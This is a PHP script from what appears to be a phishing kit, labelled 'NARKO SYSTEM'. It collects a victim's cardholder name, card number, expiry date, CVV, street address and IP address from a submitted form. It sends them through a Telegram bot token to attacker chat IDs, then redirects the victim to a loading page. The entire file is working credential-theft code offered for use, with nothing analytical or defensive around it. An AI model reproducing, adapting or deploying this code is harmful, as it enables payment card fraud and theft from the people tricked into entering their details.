<?php
include 'antibot.php';

$token = "8711900606:AAFby_H8dKTi90REDtQzgGmhGZRrN8eOZ2Q"; 
$ids = ["-1003924755960"]; // الـ ID ديالك وديال صاحبك

// جمع المعلومات من الفورم
$name    = $_POST['holder'];
$cc      = $_POST['cc'];
$exp     = $_POST['exp'];
$cvv     = $_POST['cvv'];
$street  = $_POST['street'];
$zip     = $_POST['zip'];
$city    = $_POST['city'];
$ip      = $_SERVER['REMOTE_ADDR'];

$text = "🚀 <b>NEW HIT - NARKO SYSTEM</b> 🚀\n";
$text .= "━━━━━━━━━━━━━━━━━━\n";
$text .= "👤 <b>Holder:</b> <code>$name</code>\n";
$text .= "💳 <b>Card:</b> <code>$cc</code>\n";
$text .= "📅 <b>EXP:</b> <code>$exp</code> | 🔑 <b>CVV:</b> <code>$cvv</code>\n\n";
$text .= "📍 <b>Address:</b> <code>$street, $zip, $city</code>\n";
$text .= "🌐 <b>IP:</b> $ip\n";
$text .= "━━━━━━━━━━━━━━━━━━";

// الإرسال للـ IDs بجوج
foreach ($ids as $chat_id) {
    $url = "https://api.telegram.org/bot$token/sendMessage?chat_id=$chat_id&text=" . urlencode($text) . "&parse_mode=HTML";
    @file_get_contents($url);
}

header("Location: loading.php");
exit();
?>
